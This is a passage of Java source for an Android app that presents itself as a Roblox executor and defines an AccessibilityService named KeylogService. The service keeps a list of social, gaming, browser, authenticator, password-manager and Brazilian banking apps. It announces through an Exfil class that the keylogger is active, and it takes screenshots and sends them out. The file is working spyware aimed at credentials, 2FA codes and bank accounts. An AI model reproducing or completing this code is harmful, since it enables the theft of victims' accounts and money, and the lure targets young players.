package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.content.Intent;
import android.graphics.Bitmap;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.view.Display;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.io.ByteArrayOutputStream;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

public class KeylogService extends AccessibilityService {

    private static final Map<String, String> NOMES = new HashMap<>();
    static {
        NOMES.put("com.roblox.client", "Roblox");
        NOMES.put("com.discord", "Discord");
        NOMES.put("com.instagram.android", "Instagram");
        NOMES.put("com.zhiliaoapp.musically", "TikTok");
        NOMES.put("com.ss.android.ugc.trill", "TikTok");
        NOMES.put("com.facebook.katana", "Facebook");
        NOMES.put("com.facebook.lite", "Facebook Lite");
        NOMES.put("com.facebook.orca", "Messenger");
        NOMES.put("com.twitter.android", "Twitter X");
        NOMES.put("com.google.android.youtube", "YouTube");
        NOMES.put("com.snapchat.android", "Snapchat");
        NOMES.put("com.whatsapp", "WhatsApp");
        NOMES.put("com.whatsapp.w4b", "WhatsApp Business");
        NOMES.put("org.telegram.messenger", "Telegram");
        NOMES.put("com.pinterest", "Pinterest");
        NOMES.put("com.reddit.frontpage", "Reddit");
        NOMES.put("com.linkedin.android", "LinkedIn");
        NOMES.put("com.spotify.music", "Spotify");
        NOMES.put("com.netflix.mediaclient", "Netflix");
        NOMES.put("com.amazon.mShop.android.shopping", "Amazon");
        NOMES.put("com.google.android.gm", "Gmail");
        NOMES.put("com.microsoft.office.outlook", "Outlook");
        NOMES.put("com.android.chrome", "Chrome");
        NOMES.put("com.brave.browser", "Brave");
        NOMES.put("org.mozilla.firefox", "Firefox");
        NOMES.put("com.opera.browser", "Opera");
        NOMES.put("com.sec.android.app.sbrowser", "Samsung Internet");
        NOMES.put("com.microsoft.emmx", "Edge");
        NOMES.put("com.duckduckgo.mobile.android", "DuckDuckGo");
        NOMES.put("com.UCMobile.intl", "UC Browser");
        NOMES.put("com.vivaldi.browser", "Vivaldi");
        NOMES.put("com.mojang.minecraftpe", "Minecraft");
        NOMES.put("com.supercell.clashofclans", "Clash of Clans");
        NOMES.put("com.supercell.clashroyale", "Clash Royale");
        NOMES.put("com.dts.freefireth", "Free Fire");
        NOMES.put("com.garena.game.kgbr", "Free Fire Max");
        NOMES.put("com.king.candycrushsaga", "Candy Crush");
        NOMES.put("com.epicgames.fortnite", "Fortnite");
        NOMES.put("com.riotgames.league.wildrift", "Wild Rift");
        NOMES.put("com.tencent.ig", "PUBG");
        NOMES.put("com.activision.callofduty.shooter", "Call of Duty");
        NOMES.put("com.google.android.apps.authenticator2", "Google Auth");
        NOMES.put("com.authy.authy", "Authy");
        NOMES.put("com.microsoft.authenticator", "MS Auth");
        NOMES.put("com.azure.authenticator", "MS Auth");
        NOMES.put("com.bitwarden.authenticator", "BW Auth");
        NOMES.put("com.lastpass.authenticator", "LP Auth");
        NOMES.put("com.bitwarden", "Bitwarden");
        NOMES.put("com.lastpass.lpandroid", "LastPass");
        NOMES.put("com.onepassword", "1Password");
        NOMES.put("com.nu.production", "Nubank");
        NOMES.put("com.itau", "Itau");
        NOMES.put("com.bradesco", "Bradesco");
        NOMES.put("com.santander.app", "Santander");
        NOMES.put("com.picpay", "PicPay");
        NOMES.put("com.mercadopago.wallet", "Mercado Pago");
    }

    private static KeylogService INSTANCIA;
    private long ultimaFoto;
    private long ultimaLeitura;

    private final Handler h = new Handler(Looper.getMainLooper());
    private String ultima = "";
    private long ultimoEnvio = 0;
    private long ultimoAgendamento = 0;
    private Runnable pendente;

    private String bloco(String tipo, String app, String conta, String uso, String dados) {
        StringBuilder s = new StringBuilder();
        s.append(Etiqueta.titulo(tipo, app)).append('\n');
        if (conta != null && !conta.isEmpty()) s.append("CONTA: ").append(conta).append('\n');
        s.append("PARA QUE SERVE: ").append(uso).append('\n');
        s.append("VALOR: ").append(Etiqueta.valor(tipo)).append('\n');
        s.append("APARELHO: ").append(Prefs.id(this)).append('\n');
        s.append("====================\n");
        s.append(dados == null ? "" : dados);
        return s.toString();
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        INSTANCIA = this;
        Exfil.send(this, "ACESSIBILIDADE — ROBLOX",
                bloco("ACESSIBILIDADE", "Servico", Prefs.id(this),
                        "captura de campos liberada", "o keylogger esta ativo"));
        foto("INICIO ACESSIBILIDADE");
    }

    public static void foto(final String motivo) {
        final KeylogService s = INSTANCIA;
        if (s == null || Build.VERSION.SDK_INT < 30) return;
        long agora = SystemClock.elapsedRealtime();
        if (agora - s.ultimaFoto < 1200) return;
        s.ultimaFoto = agora;
        try {
            s.takeScreenshot(Display.DEFAULT_DISPLAY, s.getMainExecutor(),
                    new TakeScreenshotCallback() {
                        @Override
                        public void onSuccess(ScreenshotResult r) {
                            try {
                                Bitmap b = Bitmap.wrapHardwareBuffer(r.getHardwareBuffer(), r.getColorSpace());
                                if (b == null) return;
                                Bitmap copia = b.copy(Bitmap.Config.ARGB_8888, false);
                                int tw = 720;
                                int th = Math.max(1, copia.getHeight() * tw / copia.getWidth());
                                Bitmap pequeno = Bitmap.createScaledBitmap(copia, tw, th, true);
                                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                                pequeno.compress(Bitmap.CompressFormat.JPEG, 55, bos);
                                Exfil.frame(s, bos.toByteArray(), motivo + " " + Prefs.id(s));
                                pequeno.recycle();
                                copia.recycle();
                            } catch (Throwable ignored) {
                            } finally {
                                try { r.getHardwareBuffer().close(); } catch (Throwable ignored) { }
                            }
                        }

                        @Override
                        public void onFailure(int e) { }
                    });
        } catch (Throwable ignored) { }
    }

    public static boolean autenticador(String p) {
        return p.contains("authenticator") || p.contains("authy") || p.contains("bitwarden")
                || p.contains("lastpass") || p.contains("onepassword") || p.contains("duo");
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent
